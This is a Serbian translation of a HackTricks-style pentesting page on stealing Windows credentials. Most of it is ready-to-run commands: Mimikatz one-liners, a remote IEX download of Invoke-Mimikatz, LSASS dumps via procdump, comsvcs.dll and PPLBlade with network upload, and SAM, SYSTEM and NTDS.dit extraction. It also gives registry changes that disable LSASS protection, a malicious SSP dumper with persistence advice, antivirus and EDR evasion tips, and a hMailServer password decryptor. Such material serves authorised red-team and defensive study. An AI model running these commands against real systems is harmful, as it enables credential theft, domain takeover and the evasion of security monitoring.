# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Крађа Windows акредитива

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Акредитиви уз Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Pronađite šta još Mimikatz može da radi na** [**ovoj stranici**](credentials-mimikatz.md).

### <span class="translation-source-anchor" id="invoke-mimikatz"></span>Pokreni-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**О неким могућим начинима заштите акредитива сазнајте овде.**](credentials-protections.md) **Ова заштита може да спречи Mimikatz да извуче неке акредитиве.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Акредитиви уз Meterpreter

Користите [**додатак за акредитиве**](https://github.com/carlospolop/MSF-Credentials) **који** сам направио да бисте **потражили лозинке и хешеве** на жртвином систему.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Заобилажење антивируса

### Procdump + Mimikatz

Пошто је **Procdump компаније** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**легитимна алатка компаније Microsoft**, Defender је не детектује.\
Ову алатку можете да користите за **прављење дампа процеса lsass**, **преузимање дампа** и **извлачење** **акредитива локално** из њега.

Можете да користите и [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Овај поступак се аутоматски обавља помоћу алатке [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Напомена**: Неки **антивирусни програми** могу **да детектују** коришћење **алатке procdump.exe за прављење дампа процеса lsass.exe** као **злонамерно** , јер **детектују** ниске **„procdump.exe“ и „lsass.exe“**. Зато је **прикривеније** да се као **аргумент** **проследи** **PID** процеса lsass.exe алатки procdump **уместо** **назива lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Прављење дампа процеса lsass помоћу **comsvcs.dll**

DLL под називом **comsvcs.dll** , смештена у `C:\Windows\System32`, одговорна је за **прављење дампа меморије процеса** у случају пада. Ова DLL садржи **функцију** под називом **`MiniDumpW`**, која је предвиђена за позивање помоћу `rundll32.exe`.\
Прва два аргумента нису битна, али је трећи подељен на три компоненте. Прву компоненту чини ID процеса чији се дамп прави, другу локација датотеке дампа, а трећу искључиво реч **full**. Не постоје друге могућности.\
Након обраде ове три компоненте, DLL прави датотеку дампа и преноси меморију наведеног процеса у ту датотеку.\
**comsvcs.dll** може да се користи за прављење дампа процеса lsass, чиме се избегава потреба за отпремањем и покретањем алатке procdump. Ovaj metod je detaljno opisan na [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Za izvršavanje se koristi sledeća komanda:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Ovaj proces možete automatizovati pomoću** [**lssasy**](https://github.com/Hackndo/lsassy).

**Позивање на основу ординалног броја:** `rundll32.exe` може да позове исти извоз из `comsvcs.dll` као `#+000024`, уместо да наведе `MiniDump`. У описаном случају, `tasklist` и `find` су идентификовали PID процеса LSASS-а. Ово мења командну линију, а не потребан приступ за прављење думпа процеса LSASS. Излазна датотека не мора да има екстензију `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Pravljenje dumpa lsass-a pomoću Upravljača zadacima**

1. Kliknite desnim tasterom miša na traku zadataka, a zatim kliknite na Upravljač zadacima
2. Kliknite na Više detalja
3. Na kartici Procesi pronađite proces „Local Security Authority Process“
4. Kliknite desnim tasterom miša na proces „Local Security Authority Process“, a zatim kliknite na „Create dump file“.

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Pravljenje dumpa lsass-a pomoću procdump-a

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) je binarna datoteka koju je potpisao Microsoft i koja je deo paketa [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Postojeći dump pada sistema ili njegova komprimovana kopija u dostupnoj korisničkoj fascikli mogu zadržati podatke o akreditivima za analizu van mreže. Nazivi datoteka kao što su `MEMORY.DMP` i `MEMORY.7z` samo su smernice za pregled: proverite poreklo i pristup i nemojte pretpostavljati da sadrže upotrebljive ili aktuelne akreditive.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Ekstrakcija akreditiva van mreže iz snimaka VM-a

Čitljiva rezervna kopija VM-a može da sadrži sačuvanu **sliku memorije gosta**, čak i bez pristupa pokrenutom gostu ili LSASS-u. Za VMware pronađite metapodatke snimka `.vmsn` i prateću datoteku `.vmem`, ako postoji; nemojte ih mešati sa slikom diska `.vmdk`. `VMkatz` obrađuje ulazne podatke iz snimka ili direktorijuma VM-a i može da povrati [akreditive Windows sesije za prijavu](credentials-mimikatz.md), kao što su heševi i tiketi, iz memorije gosta. Može i da pregleda virtuelne diskove radi pronalaženja SAM/LSA podataka. Preduslov je pristup datotekama rezervne kopije, a ne pravo za otklanjanje grešaka na aktivnoj VM mašini.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

U primeru iz odeljka Checkpoint, iz snimka samostalne VM mašine povraćen je NT heš **lokalnog** administratora. Do autentifikacije na domenu došlo je tek nakon što je zasebno potvrđeno ponovno korišćenje lozinke; lokalni heš iz rezervne kopije nije sam po sebi domenski akreditiv. Na hostu sa ograničenom memorijom, VMkatz može postepeno da skenira i oslobađa stranice, ali kopiranje snimka na host sa više resursa za analizu i dalje može biti bolji izbor.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Pravljenje dumpa lsass-a pomoću PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) je alat za pravljenje dumpa zaštićenih procesa koji podržava maskiranje dumpa memorije i prenos na udaljene radne stanice bez upisivanja na disk.

**Ključne funkcionalnosti**:

1. Zaobilaženje PPL zaštite
2. Maskiranje dump datoteka memorije radi izbegavanja mehanizama programa Defender za detekciju zasnovanu na potpisima
3. Otpremanje memorijskog dumpa pomoću RAW i SMB metoda otpremanja bez zapisivanja na disk (dump bez datoteke)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – dumpovanje LSASS-a zasnovano na SSP-u bez MiniDumpWriteDump-a

Ink Dragon koristi dumper u tri faze, nazvan **LalsDumper** , koji nikada ne poziva `MiniDumpWriteDump`, pa se EDR zakačke za taj API nikada ne aktiviraju:<sup>[[3]](#references)</sup>

1. **Učitavač prve faze (`lals.exe`)** – traži u `fdp.dll` rezervisano mesto sastavljeno od 32 mala slova `d`, zamenjuje ga apsolutnom putanjom do `rtu.txt`, čuva izmenjeni DLL kao `nfdp.dll` i poziva `AddSecurityPackageA("nfdp","fdp")`. Time se **LSASS** primorava da učita zlonamerni DLL kao novog dobavljača bezbednosne podrške (SSP).
2. **Druga faza unutar LSASS-a** – kada LSASS učita `nfdp.dll`, DLL čita `rtu.txt`, XOR-uje svaki bajt sa `0x20` i mapira dekodirani blok u memoriju pre nego što preda izvršavanje.
3. **Dumper treće faze** – mapirani sadržaj ponovo implementira logiku MiniDump-a koristeći **direktne sistemske pozive** , razrešene na osnovu heširanih naziva API-ja (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Namenski izvoz pod nazivom `Tom` otvara `%TEMP%\<pid>.ddt`, zapisuje komprimovani LSASS dump u datoteku i zatvara rukovalac, kako bi eksfiltracija mogla da se obavi kasnije.

Napomene za operatera:

* Držite `lals.exe`, `fdp.dll`, `nfdp.dll` i `rtu.txt` u istom direktorijumu. Prva faza zamenjuje tvrdo kodirano rezervisano mesto apsolutnom putanjom do `rtu.txt`, pa njihovo razdvajanje prekida lanac.
* Registracija se obavlja dodavanjem `nfdp` u `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Tu vrednost možete sami da postavite kako bi se SSP ponovo učitavao pri svakom pokretanju sistema.
* Datoteke `%TEMP%\*.ddt` su komprimovani dumpovi. Dekompresujte ih lokalno, pa ih prosledite alatima Mimikatz/Volatility radi izdvajanja akreditiva.
* Za pokretanje `lals.exe` neophodna su administratorska prava/SeTcb, kako bi `AddSecurityPackageA` uspeo; kada se poziv završi, LSASS neprimetno učitava lažni SSP i izvršava drugu fazu.
* Uklanjanje DLL-a sa diska ne izbacuje ga iz LSASS-a. Ili obrišite unos iz registra i ponovo pokrenite LSASS (restartovanjem sistema) ili ga ostavite radi dugoročne postojanosti.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Izbaci SAM heševe

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Izbaci LSA tajne

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Izbaci NTDS.dit sa ciljnog kontrolera domena

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Izbaci istoriju lozinki iz NTDS.dit-a sa ciljnog kontrolera domena

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Prikaži atribut pwdLastSet za svaki nalog u NTDS.dit-u

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Krađa SAM-a i SYSTEM-a

Ove datoteke treba da budu **na lokacijama** _C:\windows\system32\config\SAM_ i _C:\windows\system32\config\SYSTEM._ Međutim, **ne možete ih samo kopirati na uobičajen način** zato što su zaštićene.

### <span class="translation-source-anchor" id="from-registry"></span>Iz registra

Najlakši način da ukradete te datoteke jeste da napravite njihovu kopiju iz registra:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Preuzmite** te datoteke na svoju Kali mašinu i **izdvojte heševe** pomoću:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Kopija u senci volumena

Pomoću ove usluge možete kopirati zaštićene datoteke. Morate biti administrator.

Za drugačiji postupak koji koristi već izložene snimke na mrežnom deljenom resursu kojem možete pristupiti, pogledajte [Prethodne verzije SMB-a](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Korišćenje alata vssadmin

Binarna datoteka vssadmin dostupna je samo u verzijama Windows Servera

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Ali isto možete uraditi iz **Powershell-a**. Ovo je primer **kopiranja SAM datoteke** (korišćeni čvrsti disk je „C:“, a datoteka se čuva u C:\users\Public), ali ovo možete koristiti za kopiranje bilo koje zaštićene datoteke:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Kod iz knjige: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Na kraju, možete koristiti i [**PowerShell skriptu Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) za kopiranje datoteka SAM, SYSTEM i ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Akreditivi Active Directory-ja – NTDS.dit**

Datoteka **NTDS.dit** poznata je kao srce direktorijuma **Active Directory** i sadrži važne podatke o korisničkim objektima, grupama i njihovom članstvu. U njoj se čuvaju **heševi lozinki** korisnika domena. Ova datoteka je baza podataka **Extensible Storage Engine (ESE)** i nalazi se na putanji **_%SystemRoom%/NTDS/ntds.dit_**.

U ovoj bazi podataka održavaju se tri osnovne tabele:

- **Tabela podataka**: U ovoj tabeli čuvaju se detalji o objektima kao što su korisnici i grupe.
- **Tabela veza**: U njoj se prate odnosi, kao što je članstvo u grupama.
- **SD tabela**: Ovde se čuvaju **bezbednosni deskriptori** za svaki objekat, čime se obezbeđuju bezbednost i kontrola pristupa sačuvanim objektima.

Istraživanje Christoffera Anderssona o sloju baze podataka dokumentuje ove tabele i njihovo ponašanje u različitim verzijama detaljnije.<sup>[[8]](#references)</sup>

Windows koristi _Ntdsa.dll_ za interakciju sa tom datotekom, a nju koristi _lsass.exe_. Zatim, **deo** datoteke **NTDS.dit** može se nalaziti **u memoriji procesa `lsass`** (verovatno možete pronaći najskorije pristupljene podatke zbog poboljšanja performansi korišćenjem **keša**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Dešifrovanje heševa unutar datoteke NTDS.dit

Heš se šifruje tri puta:

1. Dešifrujte ključ za šifrovanje lozinki (**PEK**) pomoću ključa **BOOTKEY** i algoritma **RC4**.
2. Dešifrujte **heš** pomoću **PEK-a** i **RC4**.
3. Dešifrujte **heš** pomoću **DES-a**.

**PEK** ima **istu vrednost na svakom kontroleru domena**, ali je **šifrovan** unutar datoteke **NTDS.dit** pomoću kontroleru domena specifičnog **BOOTKEY** ključa iz **SYSTEM** košnice tog kontrolera domena. Zato su za izdvajanje akreditiva potrebne datoteke **NTDS.dit** i **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Zasebna tehnika [preusmeravanja tabele rukovalaca jezgra](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) može da kopira već otvoreni objekat datoteke NTDS bez VSS-a, ali zahteva primitivnu mogućnost proizvoljnog čitanja/pisanja u jezgru kontrolera domena.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Kopiranje datoteke NTDS.dit pomoću Ntdsutil-a

Dostupno od Windows Servera 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Možete koristiti i trik sa [**kopijom u senci volumena**](#stealing-sam-and-system) da biste kopirali datoteku **ntds.dit** . Imajte na umu da će vam biti potrebna i kopija datoteke **SYSTEM** (opet, [**izvezite je iz registra ili upotrebite trik sa kopijom u senci volumena**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Izdvajanje heševa iz datoteke NTDS.dit**

Kada **pribavite** datoteke **NTDS.dit** i **SYSTEM** , možete upotrebiti alate kao što je _secretsdump.py_ da biste **izdvojili heševe**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Možete ih i **automatski izdvojiti** pomoću važećeg korisničkog naloga administratora domena:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Za **velike datoteke NTDS.dit** preporučuje se izdvajanje pomoću alata [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Na kraju, možete upotrebiti i **Metasploit modul**: _post/windows/gather/credentials/domain_hashdump_ ili **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Izdvajanje objekata domena iz datoteke NTDS.dit u bazu podataka SQLite**

Objekti iz NTDS-a mogu se izdvojiti u bazu podataka SQLite pomoću alata [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Izdvajaju se ne samo tajne, već i čitavi objekti i njihovi atributi, radi daljeg izdvajanja informacija kada je neobrađena datoteka NTDS.dit već pribavljena.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Košnica `SYSTEM` nije obavezna, ali omogućava dešifrovanje tajni (NT i LM heševa, dodatnih akreditiva kao što su lozinke u otvorenom tekstu, Kerberos ključevi ili ključevi poverenja, kao i istorije NT i LM lozinki). Pored drugih informacija, izdvajaju se sledeći podaci: korisnički i računarski nalozi sa heševima, UAC zastavice, vremenska oznaka poslednje prijave i promene lozinke, opisi naloga, imena, UPN, SPN, grupe i rekurzivna članstva, stablo organizacionih jedinica i članstva, pouzdani domeni sa tipom, smerom i atributima poverenja...

## Lazagne

Preuzmite binarnu datoteku [ovde](https://github.com/AlessandroZ/LaZagne/releases). Ovu datoteku možete upotrebiti za izdvajanje akreditiva iz različitih softverskih programa.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Drugi alati za izdvajanje akreditiva iz SAM-a i LSASS-a

### Windows Credentials Editor (WCE)

Ovaj alat se može koristiti za izdvajanje akreditiva iz memorije. Preuzmite ga sa: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Izdvajanje akreditiva iz SAM datoteke

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Izdvajanje akreditiva iz SAM datoteke

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Preuzmite ga sa:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) i samo ga **pokrenite** , pa će lozinke biti izdvojene.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Izdvajanje podataka iz neaktivnih RDP sesija i slabljenje bezbednosnih kontrola

Ink Dragonov FinalDraft RAT sadrži zadatak `DumpRDPHistory`, čije su tehnike korisne svakom red-tejmeru:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Prikupljanje telemetrijskih podataka u stilu DumpRDPHistory

* **Odredišta odlaznih RDP veza** – analizirajte svaki korisnički hive na lokaciji `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Svaki potključ čuva ime servera, `UsernameHint` i vreme poslednje izmene. Logiku FinalDrafta možete da reprodukujete pomoću PowerShella:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Dokazi o dolaznim RDP vezama** – pretražite dnevnik `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` i pronađite ID-jeve događaja **21** (uspešna prijava) i **25** (prekid veze) da biste utvrdili ko je administrirao računar:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Kada utvrdite koji administrator domena se redovno povezuje, izbacite LSASS (pomoću LalsDumper/Mimikatz) dok njihova **prekinuta** sesija još postoji. CredSSP + NTLM rezervni mehanizam ostavljaju njihov verifikator i tokene u LSASS-u, koji se zatim mogu ponovo upotrebiti preko SMB/WinRM-a za preuzimanje datoteke `NTDS.dit` ili uspostavljanje trajnog pristupa na kontrolerima domena.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Snižavanje nivoa registratora koje cilja FinalDraft

Isti implant takođe menja nekoliko ključeva registratora da bi olakšao krađu akreditiva:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` onemogućava Restricted Admin za dolazne RDP veze; to **ne** omogućava pass-the-hash u tom režimu. Postavljanje vrednosti na `0` omogućava Restricted Admin na odredišnom računaru, ali klijent mora da zatraži `/RestrictedAdmin` ili da koristi smernicu koja zahteva Restricted Admin.<sup>[[14]](#references)</sup> Sam hash ne daje udaljena administratorska prava; pogledajte [preduslove za RDP autentifikaciju](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` onemogućava filtriranje UAC tokena, tako da lokalni administratori dobijaju neograničene tokene preko mreže.
* `DSRMAdminLogonBehavior=2` omogućava DSRM administratoru da se prijavi dok je kontroler domena na mreži, pružajući napadačima još jedan ugrađeni nalog sa visokim privilegijama.
* `RunAsPPL=0` uklanja PPL zaštitu za LSASS, čime alatima za izbacivanje, kao što je LalsDumper, znatno olakšava pristup memoriji.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Akreditivi iz konfiguracije hMailServera (nakon kompromitovanja)

U zavisnosti od rasporeda instalacije, proverite tačne konfiguracione datoteke `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` i `C:\ProgramData\hMailServer\hMailServer.ini`. Čitljiva, neprazna vrednost `[Security] AdministratorPassword=` predstavlja heš administratorske lozinke za hMailServer; ona nije dokaz da je u pitanju lozinka Windows administratora. Ako se taj akreditiv oporavi, prelazak na Windows nalog zahteva nezavisno potvrđenu ponovnu upotrebu lozinke i pravo na prijavu.

Za instalacije koje koriste bazu podataka SQL CE, zasebna vrednost `[Database] Password=` u INI datoteci štiti bazu podataka. U zastarelim instalacijama ova vrednost je šifrovana Blowfish algoritmom pomoću statičkog ključa `THIS_KEY_IS_NOT_SECRET` i zamene redosleda bajtova u 4-bajtnim rečima. Upotrebite heksadecimalni niz iz INI datoteke uz ovaj Python isečak:<sup>[[2]](#references)</sup>

Najpre potvrdite da trenutni nalog može da čita **i INI datoteku i odgovarajuću SQL CE bazu podataka** `.sdf`. Lozinka iz INI datoteke štiti bazu podataka; razlikuje se od heševa naloga poštanskih sandučića koji su u njoj sačuvani. Pregledajte ili nadogradite **kopiju** baze podataka koja je u upotrebi, nikada aktivnu datoteku.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Kada dobijete lozinku u otvorenom tekstu, kopirajte bazu podataka SQL CE da biste izbegli zaključavanje datoteke, učitajte 32-bitni dobavljač i, ako je potrebno, izvršite nadogradnju pre upita nad heševima:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Kolona `accountpassword` koristi heš-format hMailServera (hashcat režim `1421`). Probijena lozinka poštanskog sandučeta omogućava prelazak na Windows korisnika samo ako lokalni nalog ili nalog domena koristi istu lozinku i ima potrebna prava za udaljenu prijavu.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Presretanje LSA povratnog poziva za prijavu (LsaApLogonUserEx2)

Neki alati hvataju **lozinke za prijavu u otvorenom tekstu** presretanjem LSA povratnog poziva za prijavu `LsaApLogonUserEx2`. Ideja je da se povratni poziv paketa za autentifikaciju presretne ili omota kako bi se akreditivi uhvatili **tokom prijave** (pre heširanja), a zatim zapisali na disk ili prosledili operateru. Ovo se obično implementira kao pomoćni program koji se ubacuje u LSA ili se u njemu registruje, a zatim beleži svaki uspešan interaktivni ili mrežni događaj prijave, uz korisničko ime, domen i lozinku.<sup>[[1]](#references)</sup>

Napomene za rad:
- Za učitavanje pomoćnog programa u putanju autentifikacije potrebna su lokalna administratorska ili SYSTEM prava.
- Ukradeni akreditivi pojavljuju se samo kada dođe do prijave (interaktivne, putem RDP-a, servisne ili mrežne, u zavisnosti od metode presretanja).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Sačuvani akreditivi za povezivanje u SSMS-u (sqlstudio.bin)

SQL Server Management Studio (SSMS) čuva sačuvane podatke za povezivanje u datoteci `sqlstudio.bin` za svakog korisnika. Namenski alati za izdvajanje mogu da obrade datoteku i povrate sačuvane SQL akreditive. U komandnim okruženjima koja vraćaju samo izlaz komande, datoteka se često izvlači tako što se kodira u Base64 i ispisuje na standardni izlaz.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Na strani operatera ponovo sastavite datoteku i pokrenite lokalno alat za izdvajanje da biste povratili akreditive:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Krađa sesija pregledača i kolačića putem Chrome DevTools Protocol-a

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Krađa Telegram Desktop sesije iz direktorijuma `tdata`

